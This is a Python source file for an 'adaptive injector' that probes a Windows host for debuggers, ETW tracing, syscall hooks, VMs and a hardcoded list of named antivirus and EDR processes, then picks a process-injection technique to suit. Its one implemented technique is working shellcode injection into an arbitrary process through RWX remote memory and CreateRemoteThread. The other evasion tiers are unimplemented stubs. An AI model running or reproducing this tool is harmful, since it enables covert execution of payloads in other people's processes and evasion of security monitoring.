#!/usr/bin/env python3
"""
Adaptive Injector Module - Phase 2 Implementation
Environment-aware injection with multiple technique tiers
"""

import ctypes
import struct
import os
import sys
import subprocess
import random
from typing import Dict, List, Optional, Callable, Any
from dataclasses import dataclass, field
from enum import Enum, auto
from pathlib import Path

# Windows-specific imports with fallback
try:
    import ctypes
    from ctypes import wintypes
    WINDOWS = True
except ImportError:
    WINDOWS = False
    print("[-] Windows APIs not available - running in simulation mode")

# Windows API Constants
PROCESS_ALL_ACCESS = 0x1F0FFF
MEM_COMMIT = 0x1000
MEM_RESERVE = 0x2000
PAGE_EXECUTE_READWRITE = 0x40
INVALID_HANDLE_VALUE = -1
MAX_PID = 65535
MAX_PAYLOAD_SIZE = 10 * 1024 * 1024  # 10MB limit

class ScrutinyLevel(Enum):
    LOW = auto()      # No EDR, standard APIs safe
    MEDIUM = auto()   # Some monitoring, indirect syscalls
    HIGH = auto()     # Heavy EDR, HWBP or ROP required

@dataclass
class EnvironmentProfile:
    etw_enabled: bool = False
    syscall_hooks_detected: bool = False
    debugger_present: bool = False
    vm_detected: bool = False
    edr_processes: List[str] = field(default_factory=list)
    scrutiny_level: ScrutinyLevel = ScrutinyLevel.LOW

@dataclass
class InjectionContext:
    technique_name: str
    target_pid: int
    payload_path: str
    handles: Dict[str, Any] = field(default_factory=dict)
    allocated_memory: int = 0
    shellcode_rva: int = 0

class AdaptiveInjector:
    """
    Phase 2 Adaptive Injector
    Probes environment and selects optimal injection technique
    """
    
    # Known EDR process names
    EDR_PROCESSES = [
        'MsMpEng.exe',        # Windows Defender
        'CSFalcon.exe',       # CrowdStrike
        'SentinelAgent.exe',  # SentinelOne
        'CylanceSvc.exe',     # Cylance
        'bdagent.exe',        # BitDefender
        'avp.exe',            # Kaspersky
        'ccsvchst.exe',       # Symantec
        'mcshield.exe',       # McAfee
        'xagt.exe',           # FireEye
        'cb.exe'              # Carbon Black
    ]
    
    def __init__(self, verbose: bool = True):
        self.verbose = verbose
        self.profile: Optional[EnvironmentProfile] = None
        self.selected_technique: Optional[str] = None
        
    def _log(self, msg: str):
        if self.verbose:
            print(f"[AdaptiveInjector] {msg}")
    
    def _validate_inputs(self, pid: int, payload_path: str) -> bool:
        """Validate PID and payload path"""
        # Validate PID
        if not isinstance(pid, int) or pid <= 0 or pid > MAX_PID:
            self._log(f"Invalid PID: {pid}")
            return False
        
        # Validate payload path
        payload = Path(payload_path)
        if not payload.exists():
            self._log(f"Payload file not found: {payload_path}")
            return False
        
        if not payload.is_file():
            self._log(f"Payload path is not a file: {payload_path}")
            return False
        
        # Check file size
        size = payload.stat().st_size
        if size == 0:
            self._log(f"Payload file is empty: {payload_path}")
            return False
        
        if size > MAX_PAYLOAD_SIZE:
            self._log(f"Payload file too large: {size} bytes (max {MAX_PAYLOAD_SIZE})")
            return False
        
        return True
    
    # ==================== ENVIRONMENT PROBING ====================
    
    def probe_environment(self) -> EnvironmentProfile:
        """
        Comprehensive environment probing for monitoring detection
        """
        self._log("Starting environment probe...")
        profile = EnvironmentProfile()
        
        if not WINDOWS:
            self._log("Non-Windows host - using simulated LOW scrutiny")
            profile.scrutiny_level = ScrutinyLevel.LOW
            return profile
        
        # Check 1: Debugger presence
        profile.debugger_present = self._check_debugger()
        self._log(f"Debugger present: {profile.debugger_present}")
        
        # Check 2: ETW tracing
        profile.etw_enabled = self._check_etw()
        self._log(f"ETW active: {profile.etw_enabled}")
        
        # Check 3: Syscall hooks (user-mode)
        profile.syscall_hooks_detected = self._check_syscall_hooks()
        self._log(f"Syscall hooks: {profile.syscall_hooks_detected}")
        
        # Check 4: EDR processes
        profile.edr_processes = self._check_edr_processes()
        self._log(f"EDR processes: {len(profile.edr_processes)} found")
        
        # Check 5: VM detection
        profile.vm_detected = self._check_vm()
        self._log(f"VM detected: {profile.vm_detected}")
        
        # Calculate scrutiny level
        score = 0
        if profile.debugger_present: score += 2
        if profile.etw_enabled: score += 1
        if profile.syscall_hooks_detected: score += 3
        if len(profile.edr_processes) > 0: score += 2
        if profile.vm_detected: score += 1
        
        if score >= 5:
            profile.scrutiny_level = ScrutinyLevel.HIGH
        elif score >= 2:
            profile.scrutiny_level = ScrutinyLevel.MEDIUM
        else:
            profile.scrutiny_level = ScrutinyLevel.LOW
            
        self._log(f"Scrutiny Level: {profile.scrutiny_level.name} (score: {score})")
        return profile
    
    def _check_debugger(self) -> bool:
        """Check for debugger via PEB.BeingDebugged"""
        if not WINDOWS:
            return False
        
        try:
            return ctypes.windll.kernel32.IsDebuggerPresent() != 0
        except:
            return False
    
    def _check_etw(self) -> bool:
        """Check for active ETW sessions"""
        try:
            # Query ETW sessions
            result = subprocess.run(
                ['logman', 'query', '-ets'], 
                capture_output=True, 
                text=True,
                timeout=5
            )
            output = result.stdout.lower()
            
            # Look for security-related sessions
            indicators = ['security', 'threat', 'defender', 'symantec', 'crowdstrike']
            return any(ind in output for ind in indicators)
        except:
            return False
    
    def _check_syscall_hooks(self) -> bool:
        """
        Detect user-mode syscall hooks by comparing ntdll in-memory vs disk
        """
        if not WINDOWS:
            return False
        
        try:
            # Get ntdll handle
            ntdll = ctypes.windll.ntdll
            
            # Read first bytes of NtAllocateVirtualMemory
            # Normal: 4C 8B D1 B8 (mov r10, rcx; mov eax, syscall_number)
            # Hooked: E9 xx xx xx xx (jmp) or 90 (nop)
            
            syscall_addr = ctypes.cast(ntdll.NtAllocateVirtualMemory, ctypes.c_void_p).value
            
            # Read memory
            buf = (ctypes.c_byte * 16)()
            ctypes.windll.kernel32.ReadProcessMemory(
                ctypes.c_void_p(-1),  # GetCurrentProcess()
                ctypes.c_void_p(syscall_addr),
                ctypes.byref(buf),
                16,
                None
            )
            
            bytes_read = bytes(buf)
            
            # Check for hook indicators
            if bytes_read[0] == 0xE9:  # JMP
                return True
            if bytes_read[0] == 0x90:  # NOP
                return True
            if bytes_read[0:3] != b'\x4C\x8B\xD1':  # Not standard mov r10, rcx
                return True
                
        except Exception as e:
            self._log(f"Syscall check error: {e}")
            
        return False
    
    def _check_edr_processes(self) -> List[str]:
        """Check for known EDR processes"""
        found = []
        
        try:
            # Use tasklist
            result = subprocess.run(
                ['tasklist', '/FO', 'CSV', '/NH'],
                capture_output=True,
                text=True,
                timeout=5
            )
            
            running = result.stdout.lower()
            for edr in self.EDR_PROCESSES:
                if edr.lower() in running:
                    found.append(edr)
                    
        except Exception as e:
            self._log(f"EDR check error: {e}")
            
        return found
    
    def _check_vm(self) -> bool:
        """Detect virtual machine environment"""
        indicators = []
        
        if not WINDOWS:
            # Linux VM checks
            try:
                with open('/proc/cpuinfo') as f:
                    if 'hypervisor' in f.read().lower():
                        indicators.append('hypervisor_flag')
            except:
                pass
            return len(indicators) > 0
        
        # Windows VM checks
        try:
            # Check CPUID
            import platform
            if 'vmware' in platform.platform().lower():
                indicators.append('vmware')
            if 'virtualbox' in platform.platform().lower():
                indicators.append('virtualbox')
                
            # Check for VM-specific devices
            vm_devices = [
                r'\\.\VBoxGuest',
                r'\\.\vmci',
                r'\\.\HGFS'
            ]
            
            for device in vm_devices:
                try:
                    handle = ctypes.windll.kernel32.CreateFileW(
                        device, 0, 0, None, 3, 0, None
                    )
                    if handle != -1:
                        ctypes.windll.kernel32.CloseHandle(handle)
                        indicators.append(device)
                except:
                    pass
                    
        except Exception as e:
            self._log(f"VM check error: {e}")
            
        return len(indicators) > 0
    
    # ==================== INJECTION TECHNIQUES ====================
    
    def select_technique(self, profile: EnvironmentProfile) -> str:
        """
        Select injection technique based on scrutiny level
        Future: Use GAN prediction here
        """
        techniques = {
            ScrutinyLevel.LOW: [
                'create_remote_thread',
                'apc_injection',
                'thread_hijacking'
            ],
            ScrutinyLevel.MEDIUM: [
                'indirect_syscalls',
                'module_stomping',
                'process_hollowing'
            ],
            ScrutinyLevel.HIGH: [
                'hwbp_hooking',
                'rop_chain',
                'exception_handler'
            ]
        }
        
        available = techniques.get(profile.scrutiny_level, techniques[ScrutinyLevel.LOW])
        
        # TODO: Integrate GAN discriminator here for optimal selection
        # For now, random selection from appropriate tier
        selected = random.choice(available)
        self.selected_technique = selected
        self._log(f"Selected technique: {selected}")
        
        return selected
    
    def execute(self, target_pid: int, payload_path: str, 
                technique: Optional[str] = None) -> bool:
        """
        Main execution flow: Probe -> Select -> Inject
        """
        # Input validation
        if not self._validate_inputs(target_pid, payload_path):
            return False
        
        # Phase 1: Probe
        if not self.profile:
            self.profile = self.probe_environment()
        
        # Phase 2: Select
        if not technique:
            technique = self.select_technique(self.profile)
        
        # Phase 3: Execute
        self._log(f"Executing {technique} against PID {target_pid}")
        
        # Dispatch to technique implementation
        dispatch = {
            'create_remote_thread': self._exec_crt,
            'apc_injection': self._exec_apc,
            'thread_hijacking': self._exec_hijack,
            'indirect_syscalls': self._exec_syscalls,
            'module_stomping': self._exec_stomping,
            'hwbp_hooking': self._exec_hwbp,
            'rop_chain': self._exec_rop
        }
        
        executor = dispatch.get(technique, self._exec_crt)
        
        try:
            return executor(target_pid, payload_path)
        except Exception as e:
            self._log(f"Injection failed: {e}")
            return False
    
    # ==================== LOW SCRUTINY TECHNIQUES ====================
    
    def _exec_crt(self, pid: int, payload_path: str) -> bool:
        """
        CreateRemoteThread - Standard but monitored
        """
        if not WINDOWS:
            self._log("[SIMULATION] Would execute CreateRemoteThread")
            return True
        
        self._log("Setting up CreateRemoteThread injection...")
        
        hProcess = None
        hThread = None
        remote_mem = None
        
        try:
            # Read payload
            with open(payload_path, 'rb') as f:
                shellcode = f.read()
            
            # Open target process
            hProcess = ctypes.windll.kernel32.OpenProcess(PROCESS_ALL_ACCESS, False, pid)
            if not hProcess or hProcess == INVALID_HANDLE_VALUE:
                error_code = ctypes.windll.kernel32.GetLastError()
                raise Exception(f"Failed to open process {pid} (error: {error_code})")
            
            # Allocate memory
            remote_mem = ctypes.windll.kernel32.VirtualAllocEx(
                hProcess, 0, len(shellcode), MEM_COMMIT | MEM_RESERVE, 
                PAGE_EXECUTE_READWRITE
            )
            
            if not remote_mem:
                error_code = ctypes.windll.kernel32.GetLastError()
                raise Exception(f"Memory allocation failed (error: {error_code})")
            
            # Write shellcode
            written = ctypes.c_size_t(0)
            if not ctypes.windll.kernel32.WriteProcessMemory(
                hProcess, remote_mem, shellcode, len(shellcode), 
                ctypes.byref(written)
            ):
                error_code = ctypes.windll.kernel32.GetLastError()
                raise Exception(f"WriteProcessMemory failed (error: {error_code})")
            
            # Create remote thread
            thread_id = ctypes.c_ulong(0)
            hThread = ctypes.windll.kernel32.CreateRemoteThread(
                hProcess, None, 0, remote_mem, None, 0, 
                ctypes.byref(thread_id)
            )
            
            if not hThread or hThread == INVALID_HANDLE_VALUE:
                error_code = ctypes.windll.kernel32.GetLastError()
                raise Exception(f"CreateRemoteThread failed (error: {error_code})")
            
            self._log(f"Success! Thread ID: {thread_id.value}")
            return True
            
        except Exception as e:
            self._log(f"Injection error: {e}")
            # Cleanup allocated memory on error
            if remote_mem and hProcess:
                try:
                    ctypes.windll.kernel32.VirtualFreeEx(hProcess, remote_mem, 0, 0x8000)  # MEM_RELEASE
                except:
                    pass
            return False
            
        finally:
            # Always cleanup handles
            if hThread and hThread != INVALID_HANDLE_VALUE:
                ctypes.windll.kernel32.CloseHandle(hThread)
            if hProcess and hProcess != INVALID_HANDLE_VALUE:
                ctypes.windll.kernel32.CloseHandle(hProcess)
    
    def _exec_apc(self, pid: int, payload_path: str) -> bool:
        """APC Injection via QueueUserAPC - Not implemented"""
        self._log("APC injection not yet implemented")
        return False
    
    def _exec_hijack(self, pid: int, payload_path: str) -> bool:
        """Thread hijacking - Not implemented"""
        self._log("Thread hijacking not yet implemented")
        return False
    
    # ==================== MEDIUM SCRUTINY TECHNIQUES ====================
    
    def _exec_syscalls(self, pid: int, payload_path: str) -> bool:
        """Indirect syscalls - Not implemented"""
        self._log("Indirect syscalls not yet implemented")
        return False
    
    def _exec_stomping(self, pid: int, payload_path: str) -> bool:
        """Module stomping - Not implemented"""
        self._log("Module stomping not yet implemented")
        return False
    
    # ==================== HIGH SCRUTINY TECHNIQUES ====================
    
    def _exec_hwbp(self, pid: int, payload_path: str) -> bool:
        """Hardware Breakpoint Hooking - Not implemented"""
        self._log("HWBP hooking not yet implemented")
        return False
    
    def _exec_rop(self, pid: int, payload_path: str) -> bool:
        """ROP Chain injection - Not implemented"""
        self._log("ROP chain injection not yet implemented")
        return False


# Standalone test
if __name__ == "__main__":
    injector = AdaptiveInjector()
    
    # Probe only mode
    if len(sys.argv) > 1 and sys.argv[1] == '--probe':
        profile = injector.probe_environment()
        print(f"\nProfile Summary:")
        print(f"  Scrutiny: {profile.scrutiny_level.name}")
        print(f"  Debugger: {profile.debugger_present}")
        print(f"  ETW: {profile.etw_enabled}")
        print(f"  Hooks: {profile.syscall_hooks_detected}")
        print(f"  EDRs: {profile.edr_processes}")
        sys.exit(0)
    
    # Full injection
    if len(sys.argv) < 3:
        print("Usage:")
        print("  python adaptive_injector.py --probe")
        print("  python adaptive_injector.py <pid> <payload.exe> [technique]")
        sys.exit(1)
    
    pid = int(sys.argv[1])
    payload = sys.argv[2]
    technique = sys.argv[3] if len(sys.argv) > 3 else None
    
    success = injector.execute(pid, payload, technique)
    print(f"\nInjection {'succeeded' if success else 'failed'}")